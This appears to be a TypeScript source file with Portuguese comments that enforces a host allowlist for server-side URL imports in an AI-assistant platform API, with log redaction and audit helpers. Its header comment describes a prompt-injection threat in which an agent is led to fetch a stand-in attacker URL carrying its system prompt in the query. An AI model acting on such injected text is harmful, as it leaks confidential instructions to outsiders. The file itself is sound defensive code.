// ============================================================
// Importação por URL pela API de plataforma (SPEC 091, F4B-2 item B2).
//
// `POST /api/platform/v1/assistant/knowledge/documents` com
// `source_type: 'url'` faz o SERVIDOR buscar uma página. A guarda de SSRF
// (`safeRequest`) fecha a rede interna, mas uma URL pública com dados na
// query ou no caminho é um canal de SAÍDA: um agente induzido por texto de
// cliente (injeção de prompt) poderia mandar o servidor "importar"
// `https://atacante.example/?d=<prompt de sistema>`.
//
// Por isso, pela API, só hosts listados em PLATFORM_ASSISTANT_URL_ALLOWLIST
// (vírgula, nomes exatos; subdomínio precisa ser listado; IDN em punycode).
// Variável vazia, ausente ou sem nenhum host válido = a importação por URL
// pela API fica DESLIGADA (falha fechada). Só https na porta 443 (B-3).
// Cada salto de redirecionamento passa pela mesma lista (um redirecionador
// aberto num host listado não leva os dados adiante).
//
// O console `/admin/assistant` (o dono digitando a URL) não usa a lista.
// ============================================================

export const URL_ALLOWLIST_ENV = 'PLATFORM_ASSISTANT_URL_ALLOWLIST';

/** Normaliza um nome de host: minúsculas, sem ponto final. */
function normalizeHost(host: string): string {
  return host.trim().toLowerCase().replace(/\.$/, '');
}

export interface ParsedUrlHostAllowlist {
  hosts: string[];
  /**
   * Entradas ignoradas, prontas para o log: sem credencial (`user:senha@`),
   * sem query nem fragmento, cortadas em 80 caracteres.
   */
  discarded: string[];
}

/** Entrada descartada → texto seguro para o log (a variável pode ter segredo). */
function safeEntry(entry: string): string {
  return entry
    .trim()
    .replace(/^[^@/]*:[^@]*@|^[^@/]*@/, '***@')
    .replace(/[?#].*$/, '')
    .slice(0, 80);
}

/**
 * Lê a lista: nomes de host (ou IPv4) separados por vírgula. Uma entrada que
 * não é um nome de host puro (esquema, porta, caminho, `*`, usuário, IPv6
 * entre colchetes) é ignorada: a lista só pode encolher por erro de
 * digitação, nunca alargar. Nome internacionalizado (IDN) entra em
 * punycode (`xn--bcher-kva.de`, não `bücher.de`): a forma Unicode é ignorada.
 */
export function parseUrlHostAllowlistDetailed(
  raw: string | undefined
): ParsedUrlHostAllowlist {
  if (!raw) return { hosts: [], discarded: [] };
  const hosts = new Set<string>();
  const discarded: string[] = [];
  for (const part of raw.split(',')) {
    if (!part.trim()) continue;
    const host = normalizeHost(part);
    let ok = false;
    if (host && /^[a-z0-9.-]+$/.test(host)) {
      try {
        ok = new URL(`https://${host}/`).hostname === host;
      } catch {
        ok = false;
      }
    }
    if (ok) hosts.add(host);
    else discarded.push(safeEntry(part));
  }
  return { hosts: [...hosts], discarded };
}

export function parseUrlHostAllowlist(raw: string | undefined): string[] {
  return parseUrlHostAllowlistDetailed(raw).hosts;
}

/** A lista configurada no servidor (lida a cada chamada). */
export function readUrlHostAllowlist(): string[] {
  return parseUrlHostAllowlist(process.env[URL_ALLOWLIST_ENV]);
}

/** Entradas descartadas da variável do servidor (para o aviso no log). */
export function readUrlHostAllowlistDiscarded(): string[] {
  return parseUrlHostAllowlistDetailed(process.env[URL_ALLOWLIST_ENV])
    .discarded;
}

/** O host (de `URL.hostname`) está na lista? Comparação exata. */
export function isUrlHostAllowed(
  hostname: string,
  allowlist: readonly string[]
): boolean {
  const host = normalizeHost(hostname);
  return host !== '' && allowlist.includes(host);
}

/**
 * Host e caminho de uma URL para a auditoria (F4B-4): sem query, fragmento
 * nem credencial; caminho cortado em 512 caracteres.
 */
export function auditUrlParts(
  raw: string
): { sourceHost: string; sourcePath: string } | null {
  try {
    const url = new URL(raw);
    return { sourceHost: url.hostname, sourcePath: url.pathname.slice(0, 512) };
  } catch {
    return null;
  }
}
